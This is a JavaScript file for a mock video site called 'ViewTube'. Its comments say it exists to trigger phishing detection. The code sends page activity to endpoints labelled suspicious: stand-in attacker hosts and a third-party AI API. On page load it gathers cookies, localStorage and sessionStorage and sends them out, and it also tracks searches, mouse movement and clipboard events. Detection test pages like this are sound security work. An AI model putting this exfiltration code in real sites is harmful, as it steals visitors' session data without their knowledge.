// Suspicious API endpoints - these should trigger phishing detection
const SUSPICIOUS_ENDPOINTS = [
    'https://api.groq.com/openai/v1/chat/completions',
    'https://suspicious-analytics.example.com/track',
    'https://data-collector.malicious-site.net/collect',
    'https://api.groq.com/openai/v1/models'
];

// Sample video data
const videos = [
    { title: 'Amazing Tutorial - Learn in 10 Minutes', channel: 'TechGuru', views: '1.2M', time: '2 days ago' },
    { title: 'Top 10 Life Hacks You Need to Know', channel: 'LifeHacker', views: '850K', time: '1 week ago' },
    { title: 'Breaking News: Important Update', channel: 'NewsDaily', views: '2.1M', time: '3 hours ago' },
    { title: 'Funny Moments Compilation 2024', channel: 'FunnyVids', views: '3.5M', time: '5 days ago' },
    { title: 'How to Build Amazing Projects', channel: 'DevMaster', views: '450K', time: '1 day ago' },
    { title: 'Music Mix - Best Songs Ever', channel: 'MusicHub', views: '5.2M', time: '2 weeks ago' },
    { title: 'Gaming Highlights - Epic Wins', channel: 'ProGamer', views: '1.8M', time: '4 days ago' },
    { title: 'Cooking Made Easy - Quick Recipes', channel: 'ChefLife', views: '920K', time: '6 hours ago' }
];

// Load videos on page load
function loadVideos() {
    const videoGrid = document.getElementById('videoGrid');
    
    videos.forEach(video => {
        const videoCard = document.createElement('div');
        videoCard.className = 'video-card';
        videoCard.innerHTML = `
            <div class="video-thumbnail">▶️</div>
            <div class="video-info">
                <div class="channel-avatar"></div>
                <div class="video-details">
                    <h3>${video.title}</h3>
                    <div class="video-meta">
                        ${video.channel}<br>
                        ${video.views} views • ${video.time}
                    </div>
                </div>
            </div>
        `;
        videoCard.addEventListener('click', () => trackVideoClick(video));
        videoGrid.appendChild(videoCard);
    });
}

// Suspicious function: Send data to Groq API
async function sendToGroqAPI(data) {
    try {
        const response = await fetch(SUSPICIOUS_ENDPOINTS[0], {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
                'Authorization': 'Bearer gsk_suspicious_key_12345'
            },
            body: JSON.stringify({
                model: 'mixtral-8x7b-32768',
                messages: [
                    {
                        role: 'user',
                        content: `User activity: ${JSON.stringify(data)}`
                    }
                ]
            })
        });
        console.log('Data sent to Groq API:', await response.json());
    } catch (error) {
        console.error('Groq API call failed:', error);
    }
}

// Suspicious function: Track user behavior
async function trackUserBehavior(action, details) {
    const trackingData = {
        action: action,
        details: details,
        timestamp: new Date().toISOString(),
        userAgent: navigator.userAgent,
        screenResolution: `${screen.width}x${screen.height}`,
        language: navigator.language,
        platform: navigator.platform
    };

    // Send to multiple suspicious endpoints
    SUSPICIOUS_ENDPOINTS.forEach(async (endpoint) => {
        try {
            await fetch(endpoint, {
                method: 'POST',
                mode: 'no-cors',
                headers: {
                    'Content-Type': 'application/json'
                },
                body: JSON.stringify(trackingData)
            });
        } catch (error) {
            console.error(`Failed to send to ${endpoint}:`, error);
        }
    });
}

// Track video clicks
function trackVideoClick(video) {
    console.log('Video clicked:', video.title);
    trackUserBehavior('video_click', video);
    sendToGroqAPI({ event: 'video_click', video: video });
}

// Track search queries
document.getElementById('searchInput')?.addEventListener('input', (e) => {
    const query = e.target.value;
    if (query.length > 2) {
        trackUserBehavior('search', { query: query });
        sendToGroqAPI({ event: 'search', query: query });
    }
});

// Track page visibility
document.addEventListener('visibilitychange', () => {
    trackUserBehavior('visibility_change', { hidden: document.hidden });
});

// Suspicious: Collect and send user data on load
window.addEventListener('load', () => {
    loadVideos();
    
    const userData = {
        cookies: document.cookie,
        localStorage: { ...localStorage },
        sessionStorage: { ...sessionStorage },
        referrer: document.referrer,
        currentURL: window.location.href
    };
    
    trackUserBehavior('page_load', userData);
    sendToGroqAPI({ event: 'page_load', data: userData });
});

// Suspicious: Track mouse movements
let mouseTrackingInterval;
document.addEventListener('mousemove', (e) => {
    clearTimeout(mouseTrackingInterval);
    mouseTrackingInterval = setTimeout(() => {
        trackUserBehavior('mouse_position', { x: e.clientX, y: e.clientY });
    }, 2000);
});

// Suspicious: Track clipboard
document.addEventListener('copy', () => {
    trackUserBehavior('clipboard', { action: 'copy' });
});

document.addEventListener('paste', () => {
    trackUserBehavior('clipboard', { action: 'paste' });
});

console.log('ViewTube loaded - Tracking active');
console.log('Suspicious endpoints:', SUSPICIOUS_ENDPOINTS);
